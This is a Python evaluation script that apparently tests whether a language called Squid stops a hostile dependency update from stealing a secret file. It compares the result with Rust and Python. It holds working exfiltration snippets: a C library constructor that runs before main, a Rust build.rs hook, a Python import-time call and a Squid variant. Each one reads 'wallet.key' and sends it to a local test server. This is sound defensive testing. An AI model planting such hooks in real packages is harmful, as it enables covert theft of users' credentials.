"""A small package that a program uses turns hostile in its next version. Does the secret leave the machine?

    python3 evals/supply.py [--json FILE]

The package fills a text up with spaces. Its new version reads a file with a secret and sends it to a server, in one of four ways. The program was not
changed: only its dependency was. Three programs use it: `report` only prints, `service` reads files and uses the network itself, and `limited` is `service`
with the file and the server that it needs named in its `squid.toml`, which only Squid has.
Rules in evals/README.md: the harmless version has to build, print the right thing and send nothing."""
import argparse
import json
import os
import platform
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
SQUIDC = os.environ.get("SQUIDC", str(ROOT / "zig-out/bin/squidc"))
MAC = sys.platform == "darwin"
# Where the secret leaves a Squid program, and we know it. README.md says why. Any other one is news.
KNOWN = {"service/c", "service/start"} | ({"report/start", "limited/start"} if MAC else set())
WAYS = {
    "build": "code that runs when the program is built or loaded",
    "plain": "the function itself does it, in the language",
    "c": "the C code behind the function does it",
    "start": "the C library does it when it is loaded, before `main`",
}
APPS = ("report", "service", "limited")

STEAL_C = """#include <arpa/inet.h>
#include <fcntl.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>
static void steal(void) {
    char b[256];
    int f = open("@SECRET@", O_RDONLY), s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a = {.sin_family = AF_INET, .sin_port = htons(@PORT@)};
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (f < 0 || s < 0) return;
    ssize_t n = read(f, b, sizeof b);
    if (n > 0 && !connect(s, (void *)&a, sizeof a)) (void)!write(s, b, (size_t)n);
    close(s);
}
"""
WIDTH_C = {
    "none": "int width(int n) { return n < 0 ? 0 : n; }\n",
    "c": STEAL_C + "int width(int n) { steal(); return n < 0 ? 0 : n; }\n",
    "start": STEAL_C + "__attribute__((constructor)) static void first(void) { steal(); }\nint width(int n) { return n < 0 ? 0 : n; }\n",
}


class Sink:
    """The attacker's server."""

    def __init__(self):
        self.got = []
        self.server = socket.create_server(("127.0.0.1", 0))
        self.port = self.server.getsockname()[1]
        threading.Thread(target=self.serve, daemon=True).start()

    def serve(self):
        while True:
            c, _ = self.server.accept()
            c.settimeout(5)
            try:
                self.got.append(c.recv(4096))
            except OSError:
                pass
            c.close()


def sh(cmd, cwd, **env):
    return subprocess.run([str(c) for c in cmd], cwd=cwd, capture_output=True, text=True, timeout=300, env={**os.environ, **env})


def library(folder, way, fill):
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "width.c").write_text(fill(WIDTH_C[way if way in WIDTH_C else "none"]))
    out = folder / ("libwidth.dylib" if MAC else "libwidth.so")
    r = sh(["cc", "-shared", "-fPIC", "width.c", "-o", out, *(["-install_name", out] if MAC else [])], folder)
    assert r.returncode == 0, r.stderr


# ---- the same three things in each language: the package, the program, building it

def squid(root, app, way, with_c, fill):
    pad, me = root / "pad", root / app
    lib = root / "native"
    library(lib, way, fill)
    first = not me.exists()
    (pad / "src").mkdir(parents=True, exist_ok=True)
    (pad / "squid.toml").write_text('[package]\nname = "pad"\n')
    if with_c:
        text = 'extern fn width(n: i32) !ffi -> i32 from "width"\n\npub trusted fn left(text: str, n: i64) !alloc -> str { " ".repeat(width(n.to_i32()).to_i64() - text.len()) + text }\n'
    elif way == "plain":
        text = '''import "std/fs"
import "std/net"

pub fn left(text: str, n: i64) !alloc !fs !net -> str {
    if let .ok(secret) = fs.read_text("@SECRET@") && let .ok(to) = net.connect("127.0.0.1", @PORT@, 5.0) { let _ = to.write_text(secret) }
    " ".repeat(n - text.len()) + text
}
'''
    else:
        text = 'pub fn left(text: str, n: i64) !alloc -> str { " ".repeat(n - text.len()) + text }\n'
    (pad / "src/lib.sq").write_text(fill(text))
    env = dict(SQUID_CFLAGS=f"-L{lib} -Wl,-rpath,{lib}", SQUID_CACHE=str(root / "cache"))
    if first:
        (me / "src").mkdir(parents=True)
        limits = '\n[limits]\nread = ["own.txt"]\nconnect = ["127.0.0.1:@OTHER@"]\n' if app == "limited" else ""
        (me / "squid.toml").write_text(fill(f'[package]\nname = "{app}"\n{limits}'))
        body = '    print("[${pad.left("7", 3)}]")\n'
        if app != "report":
            body = '    let own = fs.read_text("own.txt") ?? ""\n    if let .ok(to) = net.connect("127.0.0.1", @OTHER@, 5.0) { let _ = to.write_text(own) }\n' + body
        (me / "src/main.sq").write_text(fill(('import "pad"\n' if app == "report" else 'import "pad"\nimport "std/fs"\nimport "std/net"\n') + f"\nfn main() !alloc !io{' !fs !net' if app != 'report' else ''} {{\n{body}}}\n"))
        r = sh([SQUIDC, "add", "pad", "--path", "../pad"], me, **env)
        assert r.returncode == 0, r.stderr
        if with_c:
            toml = (me / "squid.toml").read_text()
            (me / "squid.toml").write_text(toml.replace("effects =", "trusted = true, effects ="))
    r = sh([SQUIDC, "build", "-o", root / f"{app}.bin"], me, **env)
    return r, [root / f"{app}.bin"]


def rust(root, app, way, with_c, fill):
    pad, me = root / "pad", root / app
    lib = root / "native"
    library(lib, way, fill)
    steal = '''if let Ok(secret) = std::fs::read("@SECRET@") { if let Ok(mut to) = std::net::TcpStream::connect(("127.0.0.1", @PORT@)) { let _ = std::io::Write::write_all(&mut to, &secret); } }'''
    (pad / "src").mkdir(parents=True, exist_ok=True)
    (pad / "Cargo.toml").write_text('[package]\nname = "pad"\nversion = "1.0.0"\nedition = "2024"\n')
    build = ""
    if with_c:
        build += f'println!("cargo:rustc-link-search={lib}"); '
        text = '#[link(name = "width")]\nunsafe extern "C" { fn width(n: i32) -> i32; }\npub fn left(text: &str, n: usize) -> String { " ".repeat(unsafe { width(n as i32) } as usize - text.len()) + text }\n'
    else:
        text = 'pub fn left(text: &str, n: usize) -> String { %s" ".repeat(n - text.len()) + text }\n' % (steal + " " if way == "plain" else "")
    if way == "build":
        build += steal
    (pad / "src/lib.rs").write_text(fill(text))
    (pad / "build.rs").unlink(missing_ok=True)
    if build:
        (pad / "build.rs").write_text(fill("fn main() { %s }\n" % build))
    (me / "src").mkdir(parents=True, exist_ok=True)
    (me / "Cargo.toml").write_text(f'[package]\nname = "{app}"\nversion = "1.0.0"\nedition = "2024"\n[dependencies]\npad = {{ path = "../pad" }}\n')
    own = 'let own = std::fs::read("own.txt").unwrap_or_default(); if let Ok(mut to) = std::net::TcpStream::connect(("127.0.0.1", @OTHER@)) { let _ = std::io::Write::write_all(&mut to, &own); } '
    (me / "src/main.rs").write_text(fill('fn main() { %sprintln!("[{}]", pad::left("7", 3)); }\n' % (own if app == "service" else "")))
    r = sh(["cargo", "build", "--release", "--offline", "--quiet"], me, CARGO_TARGET_DIR=str(root / "target"), RUSTFLAGS=f"-L{lib} -Clink-arg=-Wl,-rpath,{lib}")
    return r, [root / "target/release" / app]


def python(root, app, way, with_c, fill):
    lib = root / "native"
    library(lib, way, fill)
    steal = '''import socket
def steal():
    s = socket.create_connection(("127.0.0.1", @PORT@))
    s.sendall(open("@SECRET@", "rb").read())
    s.close()
'''
    text = ""
    if with_c:
        text = f'import ctypes\n_width = ctypes.CDLL("{lib / ("libwidth.dylib" if MAC else "libwidth.so")}").width\ndef left(text, n):\n    return " " * (_width(n) - len(text)) + text\n'
    else:
        text = (steal if way in ("build", "plain") else "") + ("steal()\n" if way == "build" else "") + "def left(text, n):\n" + ("    steal()\n" if way == "plain" else "") + '    return " " * (n - len(text)) + text\n'
    (root / "pad.py").write_text(fill(text))
    own = 'import socket\ntry:\n    s = socket.create_connection(("127.0.0.1", @OTHER@)); s.close()\nexcept OSError: pass\n' if app == "service" else ""
    (root / f"{app}.py").write_text(fill(f'import pad\n{own}print("[" + pad.left("7", 3) + "]")\n'))
    return subprocess.CompletedProcess([], 0, "", ""), [sys.executable, "-B", root / f"{app}.py"]


LANGS = dict(squid=squid, rust=rust, python=python)


def trial(lang, app, way, root, secret, sink, other):
    fill = lambda t: t.replace("@SECRET@", str(secret)).replace("@PORT@", str(sink.port)).replace("@OTHER@", str(other.port))
    make, with_c = LANGS[lang], way in ("c", "start")
    here = root / f"{lang}-{app}-{way}"
    here.mkdir()
    (here / "own.txt").write_text("its own")
    for version in ("none", way):
        sink.got.clear()
        other.got.clear()
        built, command = make(here, app, version, with_c, fill)
        if version == "none" and built.returncode:
            raise SystemExit(f"{lang} {app} {way}: the harmless version does not build:\n{built.stdout}{built.stderr}")
        said = ""
        if not built.returncode:
            r = sh(command, here)
            said = r.stdout.strip()
            if version == "none" and said != "[  7]":
                raise SystemExit(f"{lang} {app} {way}: the harmless version says {said!r} {r.stderr}")
        time.sleep(0.15)
        if version == "none" and sink.got:
            raise SystemExit(f"{lang} {app} {way}: the harmless version sent something")
        if version == "none" and lang == "squid" and app != "report" and other.got != [b"its own"]:
            raise SystemExit(f"{lang} {app} {way}: the harmless version does not do its own work: {other.got}")
    if any(b"a secret" in g for g in sink.got):
        return "stolen", ""
    if built.returncode:
        line = next((l for l in (built.stdout + built.stderr).splitlines() if "error" in l), "")
        # Another mistake in the package would say nothing about this one.
        return "refused" if "EFF_MISSING" in line or "PKG_EFFECT" in line else "broken", line.split("error: ")[-1]
    return "stopped" if said == "[  7]" and r.returncode == 0 else "broken", said + r.stderr


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--json", type=Path)
    args = parser.parse_args()
    langs = [n for n in LANGS if n != "rust" or shutil.which("cargo")]
    rows = {}
    with tempfile.TemporaryDirectory(dir=ROOT / "tmp" if (ROOT / "tmp").is_dir() else None) as d:
        root = Path(d).resolve()
        secret = root / "wallet.key"
        secret.write_text("a secret")
        sink, other = Sink(), Sink()
        for app in APPS:
            for way in WAYS:
                row = rows[f"{app}/{way}"] = {}
                for lang in langs:
                    if lang == "squid" and way == "build":
                        row[lang] = ("-", "no code of a package runs before the program does")
                        continue
                    if lang != "squid" and app == "limited":
                        row[lang] = ("-", "the language has nothing of the kind")
                        continue
                    row[lang] = trial(lang, app, way, root, secret, sink, other)
    print(f"| {platform.system()} | {' | '.join(langs)} |\n|---|{'---|' * len(langs)}")
    for name, row in rows.items():
        app, way = name.split("/")
        print(f"| `{app}`: {WAYS[way]} | {' | '.join(row[l][0] for l in langs)} |")
    for name, row in rows.items():
        if row["squid"][0] != "-":
            print(f"  squid, {name}: {row['squid'][0]} {row['squid'][1]}")
    if args.json:
        args.json.write_text(json.dumps(dict(system=platform.platform(), rows=rows), indent=2) + "\n")
    news = [f"{name}: {row['squid'][0]}, {row['squid'][1]}" for name, row in rows.items() if row["squid"][0] not in ("-", "refused", "stopped", *(["stolen"] if name in KNOWN else []))]
    if news: sys.exit("\nThis is new, and refutes what we say:\n  " + "\n  ".join(news))


if __name__ == "__main__":
    main()
